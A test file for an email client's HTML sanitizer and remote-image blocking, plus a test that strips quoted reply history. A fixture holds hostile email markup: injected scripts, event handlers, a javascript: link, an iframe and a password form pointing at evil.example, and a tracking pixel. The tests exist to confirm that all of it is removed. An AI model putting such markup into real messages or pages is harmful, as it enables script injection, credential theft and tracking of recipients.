import { describe, expect, it } from 'vitest';
import { emailFrame, hasRemoteImages, sanitizeEmail } from './sanitize';
import { stripQuoted } from '../Reader';

describe('showing email safely', () => {
  const nasty = `<style>@import url(https://evil.example/x.css); p{color:red}</style>
    <p onclick="steal()">Hi <a href="javascript:alert(1)">click</a> <a href="https://example.com/ok">fine</a></p>
    <script>steal()</script><iframe src="https://evil.example"></iframe>
    <form action="https://evil.example"><input name="password"></form>
    <img src="https://tracker.example/pixel.gif" onerror="steal()">`;

  it('removes anything that could run or phone home', () => {
    const out = sanitizeEmail(nasty);
    expect(out).not.toMatch(/<script|<iframe|<form|<input|onclick|onerror|javascript:|@import/i);
    expect(out).toContain('href="https://example.com/ok"');
    expect(out).toContain('rel="noopener noreferrer"');
    expect(out).toContain('p{color:red}');
  });

  it('blocks remote images until asked', () => {
    expect(hasRemoteImages(nasty)).toBe(true);
    expect(emailFrame(nasty, false, false)).toContain("img-src data:;");
    expect(emailFrame(nasty, true, false)).toContain('img-src https: data:;');
    expect(emailFrame(nasty, false, false)).toContain("default-src 'none'");
  });
});

describe('reading a reply as a conversation', () => {
  it('drops the quoted history', () => {
    const text = 'Sounds good, see you then.\n\nOn Mon, Dec 28, 2026 at 9:14 AM Dana Reyes <dana@example.com> wrote:\n> Lunch Thursday?\n> At noon?';
    expect(stripQuoted(text)).toBe('Sounds good, see you then.');
    expect(stripQuoted('Plain note\nwith two lines')).toBe('Plain note\nwith two lines');
  });
});
